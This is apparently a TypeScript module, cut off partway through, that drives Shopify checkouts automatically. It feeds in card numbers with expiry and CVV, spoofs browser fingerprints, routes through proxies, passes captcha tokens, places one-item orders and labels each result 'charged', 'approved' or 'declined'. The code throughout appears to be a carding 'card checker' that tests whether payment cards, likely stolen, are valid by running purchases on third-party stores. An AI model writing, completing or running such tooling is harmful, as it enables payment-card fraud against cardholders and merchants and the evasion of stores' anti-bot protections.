import type { ParsedCard } from "@/models/card";
import {
  browserHeaders,
  cookieHeader,
  createShopifyFingerprint,
  mergeCookies,
  shopifyBuildId,
  type CookieJar,
  type ShopifyFingerprint,
} from "@/integrations/shopify/http";
import { buildBuyerAddress, currencyForCountry, resolveCountry, type BuyerAddress } from "@/integrations/shopify/address";
import {
  extractCaptchaRqdata,
  extractCaptchaSitekey,
  extractCheckoutSignature,
  extractCheckoutToken,
  extractCheckoutUrl,
  extractCountryCode,
  extractCurrency,
  extractPageGateway,
  extractPaymentMethodIdentifier,
  extractQueueToken,
  extractSessionToken,
  extractStableId,
  prettyGateway,
} from "@/integrations/shopify/extract";
import { POLL_QUERY, PROPOSAL_QUERY, SUBMIT_QUERY } from "@/integrations/shopify/queries";
import { isCaptchaCode, isNegotiationCode, isTerminalCode } from "@/integrations/shopify/classify";

export type CheckoutVerdict = "charged" | "approved" | "declined" | "error";

export type CheckoutOutcome = {
  readonly response: string;
  readonly verdict: CheckoutVerdict;
  readonly gateway: string;
  readonly price: string;
};

type Requester = (url: string, init?: RequestInit) => Promise<Response>;

export type Session = {
  readonly base: string;
  readonly host: string;
  readonly jar: CookieJar;
  readonly fingerprint: ShopifyFingerprint;
  readonly request: Requester;
  readonly header: (url: string) => string;
};

export function createSession(site: string, proxyUrl: string | undefined, nativeFetch: typeof fetch): Session {
  let base = site.trim();
  if (!base.startsWith("http://") && !base.startsWith("https://")) {
    base = `https://${base}`;
  }
  if (base.startsWith("http://")) {
    base = `https://${base.slice(7)}`;
  }
  base = base.replace(/\/+$/, "");
  const host = new URL(base).host;

  const jar: CookieJar = new Map();

  const sendOnce = async (url: string, init: RequestInit): Promise<Response> => {
    if (proxyUrl) {
      const built = new Request(url, init);
      (built as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(built);
    }
    return nativeFetch(url, init);
  };

  const request: Requester = async (url, init = {}) => {
    const maxHops = 10;
    let currentUrl = url;
    let currentInit: RequestInit = { ...init };

    for (let hop = 0; hop <= maxHops; hop += 1) {
      const cookie = cookieHeader(jar, currentUrl);
      const headers = new Headers(currentInit.headers);
      if (cookie) headers.set("cookie", cookie);
      const finalInit: RequestInit = { ...currentInit, headers, redirect: "manual" };

      const response = await sendOnce(currentUrl, finalInit);
      mergeCookies(jar, currentUrl, response.headers);

      const location = response.headers.get("location");
      const isRedirect = response.status >= 300 && response.status < 400 && Boolean(location);
      if (!isRedirect) return response;

      const method = (currentInit.method ?? "GET").toUpperCase();
      const dropBody = method === "POST" && (response.status === 301 || response.status === 302 || response.status === 303);
      if (dropBody) currentInit = { ...currentInit, method: "GET", body: undefined };
      currentUrl = new URL(location as string, currentUrl).toString();
    }

    throw new Error("Too many redirects");
  };

  return {
    base,
    host,
    jar,
    fingerprint: createShopifyFingerprint(),
    request,
    header: (url) => cookieHeader(jar, url),
  };
}

export type CartResult = {
  readonly outOfStock: boolean;
  readonly sessionToken: string;
  readonly queueToken: string;
  readonly checkoutUrl: string;
  readonly checkoutToken: string;
  readonly stableId: string;
  readonly currency: string;
  readonly countryCode: string;
  readonly paymentMethodIdentifier: string;
  readonly checkoutSignature: string;
  readonly address: BuyerAddress;
  readonly pageGateway: string;
  readonly captchaSitekey: string;
  readonly captchaRqdata: string;
};

const stockKeywords = [
  "stock_problems",
  "Some items in your cart are no longer available. Please update your cart.",
  "This product is currently unavailable.",
  "This item is currently out of stock but will be shipped once available.",
  "Sold Out.",
  "stock-problems",
];

function looksLikeSessionToken(token: string): boolean {
  if (/^[a-f0-9-]+$/i.test(token)) return true;
  if (/^eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+$/.test(token)) return true;
  return token.length > 50;
}

export async function loadCartAndStock(
  session: Session,
  variantId: string,
  attempts = 3,
): Promise<CartResult | null> {
  const cartUrl = `${session.base}/cart/${variantId}:1`;

  for (let attempt = 0; attempt < attempts; attempt += 1) {
    try {
      const response = await session.request(cartUrl, {
        headers: browserHeaders(session.fingerprint, {
          priority: "u=0, i",
          "sec-fetch-dest": "document",
          "sec-fetch-mode": "navigate",
          "sec-fetch-site": "none",
          "sec-fetch-user": "?1",
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      const html = await response.text();

      const sessionToken = extractSessionToken(html, response.headers);
      if (!sessionToken || !looksLikeSessionToken(sessionToken)) {
        continue;
      }
      const queueToken = extractQueueToken(html);
      if (!queueToken) {
        continue;
      }

      const outOfStock = stockKeywords.some((keyword) => html.includes(keyword));
      const currency = extractCurrency(html);
      const countryCode = extractCountryCode(html);
      const checkoutUrl = extractCheckoutUrl(html, response.url, response.headers.get("location"));
      const country = resolveCountry(currency || "", session.host, countryCode || "US");
      const address = buildBuyerAddress(country, currency || currencyForCountry(country));

      return {
        outOfStock,
        sessionToken,
        queueToken,
        checkoutUrl,
        checkoutToken: extractCheckoutToken(checkoutUrl),
        stableId: extractStableId(html),
        currency,
        countryCode,
        paymentMethodIdentifier: extractPaymentMethodIdentifier(html),
        checkoutSignature: extractCheckoutSignature(html),
        address,
        pageGateway: extractPageGateway(html),
        captchaSitekey: extractCaptchaSitekey(html),
        captchaRqdata: extractCaptchaRqdata(html),
      };
    } catch {
      continue;
    }
  }

  return null;
}

export async function createCardSession(
  session: Session,
  card: ParsedCard,
  address: BuyerAddress,
): Promise<string | null> {
  const url = "https://checkout.pci.shopifyinc.com/sessions";
  const name = [address.firstName, address.lastName].filter(Boolean).join(" ") || "Test User";
  const body = {
    credit_card: {
      number: card.number,
      month: card.month,
      year: card.year,
      verification_value: card.cvv,
      start_month: null,
      start_year: null,
      issue_number: "",
      name,
    },
    payment_session_scope: session.host,
  };

  for (let attempt = 0; attempt < 2; attempt += 1) {
    try {
      const response = await session.request(url, {
        method: "POST",
        headers: {
          accept: "application/json",
          "accept-language": session.fingerprint.acceptLanguage,
          "cache-control": "no-cache",
          "content-type": "application/json",
          origin: "https://checkout.pci.shopifyinc.com",
          pragma: "no-cache",
          priority: "u=1, i",
          referer: "https://checkout.pci.shopifyinc.com/",
          "sec-ch-ua": session.fingerprint.secChUa,
          "sec-ch-ua-mobile": "?0",
          "sec-ch-ua-platform": session.fingerprint.uaPlatform,
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin",
          "sec-fetch-storage-access": "active",
          "user-agent": session.fingerprint.userAgent,
        },
        body: JSON.stringify(body),
      });
      if (response.status !== 200) {
        await response.text();
        continue;
      }
      const payload: unknown = await response.json();
      if (payload && typeof payload === "object") {
        const id = (payload as Record<string, unknown>).id;
        if (typeof id === "string" && id) return id;
      }
    } catch {
      continue;
    }
  }

  return null;
}

type Json = Record<string, unknown>;

function asRecord(value: unknown): Json {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Json) : {};
}

function asArray(value: unknown): unknown[] {
  return Array.isArray(value) ? value : [];
}

function asString(value: unknown): string {
  return typeof value === "string" ? value : "";
}

function checkoutHeaders(
  session: Session,
  checkoutToken: string,
  sessionToken: string,
  kind: "proposal" | "submit" | "poll",
): Record<string, string> {
  const headers: Record<string, string> = {
    accept: "application/json",
    "accept-language": session.fingerprint.acceptLanguage,
    "content-type": "application/json",
    origin: session.base,
    priority: "u=1, i",
    "sec-ch-ua": session.fingerprint.secChUa,
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": session.fingerprint.uaPlatform,
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "user-agent": session.fingerprint.userAgent,
    "x-checkout-one-session-token": sessionToken,
    "x-checkout-web-build-id": shopifyBuildId,
    "x-checkout-web-deploy-stage": "production",
    "x-checkout-web-server-handling": "fast",
    "x-checkout-web-server-rendering": kind === "poll" ? "no" : "yes",
    "x-checkout-web-source-id": checkoutToken,
  };
  if (kind === "poll") {
    headers.referer = session.base;
  } else {
    headers.referer = `${session.base}/checkouts/cn/${checkoutToken}/en-us/`;
    headers["shopify-checkout-client"] = "checkout-web/1.0";
    headers["shopify-checkout-source"] = `id="${checkoutToken}", type="cn"`;
  }
  return headers;
}

function cleanCheckoutToken(checkoutUrl: string, base: string, stableId: string): string {
  if (!checkoutUrl) return stableId;
  const stripped = checkoutUrl.replace(base, "").replace("/checkouts/cn/", "");
  const segment = stripped.split("/")[0] ?? "";
  return segment.split("?")[0] ?? stableId;
}

export type ProposalData = {
  queueToken: string;
  gateway: string;
  delamount: string;
  tax: string;
  handle: string;
  currencycode: string;
  totalamt: string;
  isShipping: string;
  price: string;
  stableId: string;
  variantId: string;
  requiresShipping: boolean;
  signedHandles: string[];
  destinationCoords: { latitude: number; longitude: number } | null;
  captcha: Json | null;
  captchaSitekey: string;
  captchaRqdata: string;
  errors: Json[];
  pollDelay: number | null;
  pollTaskId: string | null;
  needsShippingPoll: boolean;
  rates: Json[];
};

function emptyProposal(): ProposalData {
  return {
    queueToken: "",
    gateway: "Unknown",
    delamount: "0.00",
    tax: "0.00",
    handle: "",
    currencycode: "",
    totalamt: "0.00",
    isShipping: "NONE",
    price: "0.00",
    stableId: "",
    variantId: "",
    requiresShipping: false,
    signedHandles: [],
    destinationCoords: null,
    captcha: null,
    captchaSitekey: "",
    captchaRqdata: "",
    errors: [],
    pollDelay: null,
    pollTaskId: null,
    needsShippingPoll: false,
    rates: [],
  };
}

function paymentGateway(paymentLines: unknown[]): string {
  for (const line of paymentLines) {
    const record = asRecord(line);
    const method = asRecord(record.paymentMethod);
    const direct = asRecord(method.directPaymentMethod);
    const identifier = asString(direct.paymentMethodIdentifier);
    if (identifier) {
      const pretty = prettyGateway(identifier);
      if (pretty) return pretty;
    }
    const name = asString(record.name) || asString(record.gateway) || asString(record.paymentMethodName);
    if (name) {
      const pretty = prettyGateway(name);
      if (pretty) return pretty;
    }
  }
  return "";
}

function extractProposal(payload: unknown): ProposalData {
  const result = emptyProposal();
  const root = asRecord(payload);
  if (Array.isArray(root.errors)) {
    result.errors = root.errors.map(asRecord);
  }
  const data = asRecord(root.data);
  const sessionData = asRecord(data.session);
  const negotiate = asRecord(sessionData.negotiate);
  const negoResult = asRecord(negotiate.result);

  const negotiateErrors = asArray(negotiate.errors).map(asRecord);
  if (negotiateErrors.length > 0) {
    const inner = asArray(negoResult.errors).map(asRecord);
    result.errors = [...result.errors, ...negotiateErrors, ...inner];
  }

  result.queueToken = asString(negoResult.queueToken);

  const sellerProposal = asRecord(negoResult.sellerProposal);
  const buyerProposal = asRecord(negoResult.buyerProposal);
  if (Object.keys(sellerProposal).length === 0) {
    return result;
  }

  const payment = asRecord(sellerProposal.payment);
  const paymentLines = asArray(payment.availablePayments).length > 0
    ? asArray(payment.availablePayments)
    : asArray(payment.paymentLines);
  const gateway = paymentGateway(paymentLines);
  if (gateway) result.gateway = gateway;

  const delivery = asRecord(sellerProposal.delivery);
  const deliveryLines = asArray(delivery.deliveryLines).map(asRecord);
  if (sellerProposal.isShippingRequired === true) {
    result.requiresShipping = true;
  }

  if (deliveryLines.length > 0) {
    const firstDelivery = deliveryLines[0] as Json;
    const methodTypes = asArray(firstDelivery.deliveryMethodTypes);
    result.isShipping = asString(methodTypes[0]) || "NONE";
    result.requiresShipping = result.isShipping === "SHIPPING";

    const destination = asRecord(firstDelivery.destinationAddress);
    const coords = asRecord(destination.coordinates);
    if (Object.keys(coords).length > 0) {
      result.destinationCoords = {
        latitude: Number(coords.latitude ?? 0),
        longitude: Number(coords.longitude ?? 0),
      };
    }

    const selected = asRecord(firstDelivery.selectedDeliveryStrategy);
    const available = asArray(firstDelivery.availableDeliveryStrategies).map(asRecord);
    const destinationStrategies = asArray(firstDelivery.destinationDeliveryStrategies).map(asRecord);

    if (asString(selected.handle)) {
      result.handle = asString(selected.handle);
    } else if (available.length > 0) {
      const first = available[0] as Json;
      result.handle = asString(first.handle);
      const amount = asRecord(asRecord(first.amount).value);
      result.delamount = asString(amount.amount) || "0.00";
    } else if (destinationStrategies.length > 0) {
      for (const dest of destinationStrategies) {
        for (const strategy of asArray(dest.deliveryStrategies).map(asRecord)) {
          if (asString(strategy.handle)) {
            result.handle = asString(strategy.handle);
            const amount = asRecord(asRecord(strategy.amount).value);
            if (asString(amount.amount)) result.delamount = asString(amount.amount);
            break;
          }
        }
        if (result.handle) break;
      }
    }

    if (available.length > 0 && (!result.delamount || result.delamount === "0.00")) {
      const first = available[0] as Json;
      const amount = asRecord(asRecord(first.amount).value);
      if (asString(amount.amount)) result.delamount = asString(amount.amount);
    }

    const collected = new Map<string, Json>();
    const addRate = (strategy: Json) => {
      const handle = asString(strategy.handle);
      if (!handle) return;
      const amount = asRecord(asRecord(strategy.amount).value);
      collected.set(handle, {
        handle,
        title: asString(strategy.title),
        amount: asString(amount.amount),
      });
    };
    for (const strategy of available) addRate(strategy);
    for (const dest of destinationStrategies) {
      for (const strategy of asArray(dest.deliveryStrategies).map(asRecord)) addRate(strategy);
    }
    result.rates = [...collected.values()];
  }

  if (Object.keys(buyerProposal).length > 0) {
    const buyerDelivery = asRecord(buyerProposal.delivery);
    const buyerLines = asArray(buyerDelivery.deliveryLines).map(asRecord);
    if (buyerLines.length > 0) {
      const firstBuyer = buyerLines[0] as Json;
      const buyerMethodTypes = asArray(firstBuyer.deliveryMethodTypes);
      if (buyerMethodTypes.length > 0) {
        result.isShipping = asString(buyerMethodTypes[0]);
        result.requiresShipping = result.isShipping === "SHIPPING";
      }
      if (!result.handle) {
        const selected = asRecord(firstBuyer.selectedDeliveryStrategy);
        if (asString(selected.handle)) result.handle = asString(selected.handle);
      }
    }
    if (buyerProposal.isShippingRequired === true) result.requiresShipping = true;
  }

  const expectations = asRecord(sellerProposal.deliveryExpectations);
  const expectationsList = asArray(expectations.deliveryExpectations).map(asRecord);
  const pollDelay = expectations.pollDelay;
  const taskId = asString(expectations.taskId);
  if (typeof pollDelay === "number" && taskId && !result.handle && result.requiresShipping) {
    result.pollDelay = pollDelay;
    result.pollTaskId = taskId;
    result.needsShippingPoll = true;
  } else if (!result.handle && result.requiresShipping) {
    result.pollDelay = 1000;
    result.needsShippingPoll = true;
  }

  for (const expectation of expectationsList) {
    const signed = asString(expectation.signedHandle);
    if (signed) result.signedHandles.push(signed);
  }

  const tax = asRecord(sellerProposal.tax);
  const taxValue = asRecord(asRecord(tax.totalTaxAmount).value);
  result.tax = asString(taxValue.amount) || "0.00";
  result.currencycode = asString(taxValue.currencyCode) || asString(sellerProposal.currencyCode);

  const runningTotal = asRecord(sellerProposal.runningTotal);
  const runningValue = asRecord(runningTotal.value);
  result.totalamt = asString(runningValue.amount) || "0.00";

  const merchandise = asRecord(sellerProposal.merchandise);
  const merchandiseLines = asArray(merchandise.merchandiseLines).map(asRecord);
  if (merchandiseLines.length > 0) {
    const firstLine = merchandiseLines[0] as Json;
    result.stableId = asString(firstLine.stableId);
    const merch = asRecord(firstLine.merchandise);
    const price = asRecord(merch.price);
    result.price = asString(price.amount) || "0.00";
    const variantFull = asString(merch.variantId);
    if (variantFull) result.variantId = variantFull.split("/").at(-1) ?? "";
    if (merch.requiresShipping === true) result.requiresShipping = true;
  }

  let captcha = asRecord(sellerProposal.captcha);
  if (Object.keys(captcha).length === 0) captcha = asRecord(negoResult.captcha);
  if (captcha.__typename === "PendingTerms") {
    captcha = {};
  }
  if (Object.keys(captcha).length > 0) {
    result.captcha = {
      provider: asString(captcha.provider),
      challenge: asString(captcha.challenge),
      token: asString(captcha.token),
    };
    result.captchaSitekey = asString(captcha.sitekey) || asString(captcha.siteKey);
    result.captchaRqdata = asString(captcha.rqdata) || asString(captcha.rqData);
  }

  return result;
}

function streetAddress(address: BuyerAddress, country: string, withCoordinates: boolean): Json {
  const base: Json = {
    address1: address.street,
    address2: address.address2,
    city: address.city,
    countryCode: country,
    postalCode: address.postcode,
    firstName: address.firstName,
    lastName: address.lastName,
    zoneCode: address.state,
    phone: address.phone,
  };
  if (withCoordinates && address.latitude !== undefined && address.longitude !== undefined) {
    base.coordinates = { latitude: address.latitude, longitude: address.longitude };
  }
  return base;
}

function proposalPayload(
  cart: CartResult,
  variantId: string,
  price: string,
  captchaToken: string | null,
  captchaChallenge: string,
  pollTaskId: string | null,
): Json {
  const address = cart.address;
  const country = address.country;
  const currency = address.currency;
  const deliveryLine: Json = {
    destination: {
      partialStreetAddress: {
        ...streetAddress(address, country, true),
        oneTimeUse: false,
      },
    },
    selectedDeliveryStrategy: {
      deliveryStrategyMatchingConditions: {
        estimatedTimeInTransit: { any: true },
        shipments: { any: true },
      },
      options: {},
    },
    targetMerchandiseLines: { any: true },
    deliveryMethodTypes: ["SHIPPING", "LOCAL"],
    expectedTotalPrice: { any: true },
    destinationChanged: true,
  };

  const variables: Json = {
    sessionInput: { sessionToken: cart.sessionToken },
    queueToken: cart.queueToken,
    discounts: { lines: [], acceptUnexpectedDiscounts: true },
    delivery: {
      deliveryLines: [deliveryLine],
      noDeliveryRequired: [],
      useProgressiveRates: false,
      prefetchShippingRatesStrategy: null,
      supportsSplitShipping: true,
    },
    deliveryExpectations: {
      deliveryExpectationLines: pollTaskId ? [{ taskId: pollTaskId }] : [],
    },
    merchandise: {
      merchandiseLines: [
        {
          stableId: cart.stableId,
          merchandise: {
            productVariantReference: {
              id: `gid://shopify/ProductVariantMerchandise/${variantId}`,
              variantId: `gid://shopify/ProductVariant/${variantId}`,
              properties: [{ name: "_minimum_allowed", value: { string: "" } }],
              sellingPlanId: null,
              sellingPlanDigest: null,
            },
          },
          quantity: { items: { value: 1 } },
          expectedTotalPrice: { value: { amount: price, currencyCode: currency } },
          lineComponentsSource: null,
          lineComponents: [],
        },
      ],
    },
    payment: {
      totalAmount: { any: true },
      paymentLines: [],
      billingAddress: { streetAddress: streetAddress(address, country, false) },
    },
    buyerIdentity: {
      customer: { presentmentCurrency: currency, countryCode: country },
      email: address.email,
      emailChanged: address.emailChanged,
      phoneCountryCode: country,
      marketingConsent: [],
      shopPayOptInPhone: { countryCode: country },
      rememberMe: false,
    },
    tip: { tipLines: [] },
    taxes: {
      proposedAllocations: null,
      proposedTotalAmount: null,
      proposedTotalIncludedAmount: { value: { amount: "0", currencyCode: currency } },
      proposedMixedStateTotalAmount: null,
      proposedExemptions: [],
    },
    note: { message: null, customAttributes: [] },
    localizationExtension: { fields: [] },
    nonNegotiableTerms: null,
    scriptFingerprint: {
      signature: null,
      signatureUuid: null,
      lineItemScriptChanges: [],
      paymentScriptChanges: [],
      shippingScriptChanges: [],
    },
    optionalDuties: { buyerRefusesDuties: false },
  };

  if (captchaToken) {
    variables.captcha = {
      provider: "hcaptcha",
      challenge: captchaChallenge || "comparison_challenge_type",
      token: captchaToken,
    };
  }

  return { query: PROPOSAL_QUERY, variables, operationName: "Proposal" };
}

export async function sendProposal(
  session: Session,
  cart: CartResult,
  variantId: string,
  price: string,
  captchaToken: string | null,
  captchaChallenge: string,
): Promise<ProposalData | null> {
  const token = cleanCheckoutToken(cart.checkoutUrl, session.base, cart.stableId);
  const url = `${session.base}/checkouts/unstable/graphql?operationName=Proposal`;
  const headers = checkoutHeaders(session, token, cart.sessionToken, "proposal");

  for (let attempt = 0; attempt < 3; attempt += 1) {
    try {
      const response = await session.request(url, {
        method: "POST",
        headers,
        body: JSON.stringify(proposalPayload(cart, variantId, price, captchaToken, captchaChallenge, null)),
      });
      if (response.status !== 200) {
        await response.text();
        continue;
      }
      const payload: unknown = await response.json();
      let extracted = extractProposal(payload);
      if (!extracted.currencycode) extracted.currencycode = cart.address.currency;

      if (extracted.needsShippingPoll && extracted.requiresShipping) {
        const delayMs = extracted.pollDelay ?? 500;
        const waitMs = Math.max(150, Math.min(delayMs, 500));
        for (let pollAttempt = 0; pollAttempt < 3; pollAttempt += 1) {
          await Bun.sleep(waitMs);
          const pollResponse = await session.request(url, {
            method: "POST",
            headers,
            body: JSON.stringify(
              proposalPayload(
                cart,
                variantId,
                price,
                captchaToken,
                captchaChallenge,
                extracted.pollTaskId,
              ),
            ),
          });
          if (pollResponse.status !== 200) {
            await pollResponse.text();
            continue;
          }
          const pollJson: unknown = await pollResponse.json();
          const pollData = extractProposal(pollJson);
          if (!pollData.currencycode) pollData.currencycode = cart.address.currency;
          if (pollData.handle || !pollData.needsShippingPoll) {
            extracted = pollData;
            break;
          }
        }
      }

      if (extracted.queueToken === "") extracted.queueToken = cart.queueToken;
      return extracted;
    } catch {
      continue;
    }
  }

  return null;
}

function randomSuffix(length: number): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += alphabet[Math.floor(Math.random() * alphabet.length)];
  }
  return out;
}

function submitPayload(
  session: Session,
  cart: CartResult,
  proposal: ProposalData,
  variantId: string,
  cctoken: string,
  token: string,
): Json {
  const address = cart.address;
  const country = address.country;
  const currencyCode = proposal.currencycode || cart.address.currency;
  const requiresShipping = proposal.requiresShipping;
  const deliveryHandle = proposal.handle;
  const deliveryAmount = proposal.delamount || "0.00";
  const totalAmount = proposal.totalamt || proposal.price || "0.00";
  const taxAmount = proposal.tax || "0.00";

  const signedHandles = proposal.signedHandles;
  const deliveryExpectationLines = signedHandles.length > 0
    ? signedHandles.map((handle) => ({ signedHandle: handle }))
    : proposal.pollTaskId
      ? [{ taskId: proposal.pollTaskId }]
      : [];

  let deliveryLine: Json;
  if (requiresShipping && deliveryHandle) {
    const street: Json = { ...streetAddress(address, country, false), oneTimeUse: false };
    const coords = proposal.destinationCoords ?? (
      address.latitude !== undefined && address.longitude !== undefined
        ? { latitude: address.latitude, longitude: address.longitude }
        : null
    );
    if (coords) street.coordinates = coords;
    deliveryLine = {
      destination: { streetAddress: street },
      selectedDeliveryStrategy: {
        deliveryStrategyByHandle: { handle: deliveryHandle, customDeliveryRate: false },
        options: {},
      },
      targetMerchandiseLines: { lines: [{ stableId: cart.stableId }] },
      deliveryMethodTypes: ["SHIPPING"],
      expectedTotalPrice: { value: { amount: deliveryAmount, currencyCode } },
      destinationChanged: false,
    };
  } else if (requiresShipping) {
    deliveryLine = {
      destination: { streetAddress: { ...streetAddress(address, country, false), oneTimeUse: false } },
      selectedDeliveryStrategy: {
        deliveryStrategyMatchingConditions: {
          estimatedTimeInTransit: { any: true },
          shipments: { any: true },
        },
        options: {},
      },
      targetMerchandiseLines: { lines: [{ stableId: cart.stableId }] },
      deliveryMethodTypes: ["SHIPPING"],
      expectedTotalPrice: { any: true },
      destinationChanged: true,
    };
  } else {
    deliveryLine = {
      selectedDeliveryStrategy: {
        deliveryStrategyMatchingConditions: {
          estimatedTimeInTransit: { any: true },
          shipments: { any: true },
        },
        options: {},
      },
      targetMerchandiseLines: { lines: [{ stableId: cart.stableId }] },
      deliveryMethodTypes: ["NONE"],
      expectedTotalPrice: { any: true },
      destinationChanged: true,
    };
  }

  const billingStreet = streetAddress(address, country, false);

  return {
    query: SUBMIT_QUERY,
    variables: {
      input: {
        sessionInput: { sessionToken: cart.sessionToken },
        queueToken: cart.queueToken,
        discounts: { lines: [], acceptUnexpectedDiscounts: true },
        delivery: {
          deliveryLines: [deliveryLine],
          noDeliveryRequired: [],
          useProgressiveRates: false,
          prefetchShippingRatesStrategy: null,
          supportsSplitShipping: true,
        },
        deliveryExpectations: { deliveryExpectationLines },
        merchandise: {
          merchandiseLines: [
            {
              stableId: cart.stableId,
              merchandise: {
                productVariantReference: {
                  id: `gid://shopify/ProductVariantMerchandise/${variantId}`,
                  variantId: `gid://shopify/ProductVariant/${variantId}`,
                  properties: [],
                  sellingPlanId: null,
                  sellingPlanDigest: null,
                },
              },
              quantity: { items: { value: 1 } },
              expectedTotalPrice: { value: { amount: proposal.price || "0.00", currencyCode } },
              lineComponentsSource: null,
              lineComponents: [],
            },
          ],
        },
        payment: {
          totalAmount: { any: true },
          paymentLines: [
            {
              paymentMethod: {
                directPaymentMethod: {
                  paymentMethodIdentifier: cart.paymentMethodIdentifier,
                  sessionId: cctoken,
                  billingAddress: { streetAddress: billingStreet },
                  cardSource: null,
                },
                giftCardPaymentMethod: null,
                redeemablePaymentMethod: null,
                walletPaymentMethod: null,
                walletsPlatformPaymentMethod: null,
                localPaymentMethod: null,
                paymentOnDeliveryMethod: null,
                paymentOnDeliveryMethod2: null,
                manualPaymentMethod: null,
                customPaymentMethod: null,
                offsitePaymentMethod: null,
                customOnsitePaymentMethod: null,
                deferredPaymentMethod: null,
                customerCreditCardPaymentMethod: null,
                paypalBillingAgreementPaymentMethod: null,
              },
              amount: { value: { amount: totalAmount, currencyCode } },
              dueAt: null,
            },
          ],
          billingAddress: { streetAddress: billingStreet },
        },
        buyerIdentity: {
          customer: { presentmentCurrency: currencyCode, countryCode: country },
          email: address.email,
          emailChanged: address.emailChanged,
          phoneCountryCode: country,
          marketingConsent: [],
          shopPayOptInPhone: { countryCode: country },
        },
        tip: { tipLines: [] },
        taxes: {
          proposedAllocations: null,
          proposedTotalAmount: { value: { amount: taxAmount, currencyCode } },
          proposedTotalIncludedAmount: null,
          proposedMixedStateTotalAmount: null,
          proposedExemptions: [],
        },
        note: { message: null, customAttributes: [] },
        localizationExtension: { fields: [] },
        nonNegotiableTerms: null,
        scriptFingerprint: {
          signature: null,
          signatureUuid: null,
          lineItemScriptChanges: [],
          paymentScriptChanges: [],
          shippingScriptChanges: [],
        },
        optionalDuties: { buyerRefusesDuties: false },
      },
      attemptToken: `${token}-${randomSuffix(12)}`,
      metafields: [],
      analytics: {
        requestUrl: `${session.base}/checkouts/cn/${token}`,
        pageId: cart.stableId,
      },
    },
    operationName: "SubmitForCompletion",
  };
}

export type SubmitOutcome = {
  readonly receiptId: string;
  readonly receiptType: string;
  readonly errorCode: string;
  readonly errorCodes: string[];
};

function submitResult(payload: unknown): SubmitOutcome {
  const root = asRecord(payload);
  const data = asRecord(root.data);
  const submit = asRecord(data.submitForCompletion);
  const receipt = asRecord(submit.receipt);
  const errors = asArray(submit.errors).map(asRecord);
  return {
    receiptId: asString(receipt.id),
    receiptType: asString(receipt.__typename),
    errorCode: asString(errors[0]?.code),
    errorCodes: errors.map((error) => asString(error.code)),
  };
}

export async function sendSubmit(
  session: Session,
  cart: CartResult,
  proposal: ProposalData,
  variantId: string,
  cctoken: string,
  captchaToken: string | null,
): Promise<SubmitOutcome | null> {
  const token = cleanCheckoutToken(cart.checkoutUrl, session.base, cart.stableId);
  const url = `${session.base}/checkouts/unstable/graphql?operationName=SubmitForCompletion`;
  const headers = checkoutHeaders(session, token, cart.sessionToken, "submit");

  for (let attempt = 0; attempt < 3; attempt += 1) {
    try {
      let payload = submitPayload(session, cart, proposal, variantId, cctoken, token);
      if (captchaToken) {
        const variables = asRecord(payload.variables);
        const input = asRecord(variables.input);
        input.captcha = {
          provider: "hcaptcha",
          challenge: asString(asRecord(proposal.captcha).challenge) || "comparison_challenge_type",
          token: captchaToken,
        };
        variables.input = input;
        payload = { ...payload, variables };
      }

      for (let negotiation = 0; negotiation <= 4; negotiation += 1) {
        if (negotiation > 0) {
          const variables = asRecord(payload.variables);
          variables.attemptToken = `${token}-${randomSuffix(12)}`;
          payload = { ...payload, variables };
        }

        const response = await session.request(url, {
          method: "POST",
          headers,
          body: JSON.stringify(payload),
        });
        if (response.status !== 200) {
          await response.text();
          break;
        }

        const body: unknown = await response.json();
        const outcome = submitResult(body);
        if (outcome.receiptId) {
          return outcome;
        }
        if (outcome.errorCodes.length === 0) {
          return outcome;
        }
        if (outcome.errorCodes.some((code) => isCaptchaCode(code))) {
          return outcome;
        }
        if (outcome.errorCodes.some((code) => isTerminalCode(code))) {
          return outcome;
        }
        if (!outcome.errorCodes.some((code) => isNegotiationCode(code)) || negotiation === 4) {
          return outcome;
        }

        const sellerProposal = asRecord(asRecord(asRecord(asRecord(body).data).submitForCompletion).sellerProposal);
        payload = negotiateSubmit(payload, sellerProposal, outcome.errorCodes, proposal, body);
        const variables = asRecord(payload.variables);
        const input = asRecord(variables.input);
        if (input.captcha) {
          delete input.captcha;
          variables.input = input;
          payload = { ...payload, variables };
        }
        await Bun.sleep(outcome.errorCodes.includes("WAITING_PENDING_TERMS") ? 500 : 100);
      }
    } catch {
      continue;
    }
  }

  return null;
}

function negotiateSubmit(
  payload: Json,
  sellerProposal: Json,
  errorCodes: readonly string[],
  proposal: ProposalData,
  body: unknown,
): Json {
  const variables = asRecord(payload.variables);
  const input = asRecord(variables.input);
  const taxes = asRecord(input.taxes);
  const payment = asRecord(input.payment);
  const paymentLines = asArray(payment.paymentLines).map(asRecord);

  const hasPending = errorCodes.includes("WAITING_PENDING_TERMS");
  const hasCurrencyMismatch =
    errorCodes.includes("BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP") ||
    errorCodes.includes("BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH");
  const hasDeliveryChanged = errorCodes.includes("DELIVERY_DELIVERY_LINE_DETAIL_CHANGED");

  const taxBlock = asRecord(sellerProposal.tax);
  const taxValue = asRecord(asRecord(taxBlock.totalTaxAmount).value);
  const newTax = asString(taxValue.amount) || "0";
  const runningValue = asRecord(asRecord(sellerProposal.runningTotal).value);
  const newTotal = asString(runningValue.amount);
  const sellerCurrency = asString(runningValue.currencyCode) || asString(taxValue.currencyCode);
  const newQueueToken =
    asString(asRecord(asRecord(asRecord(body).data).submitForCompletion).queueToken) ||
    asString(sellerProposal.queueToken);

  const taxCurrency = asString(asRecord(asRecord(taxes.proposedTotalAmount).value).currencyCode);
  taxes.proposedTotalAmount = { value: { amount: newTax, currencyCode: taxCurrency || proposal.currencycode } };
  input.taxes = taxes;

  if (newTotal && !hasPending && paymentLines.length > 0) {
    const line = paymentLines[0] as Json;
    const lineCurrency = asString(asRecord(asRecord(line.amount).value).currencyCode);
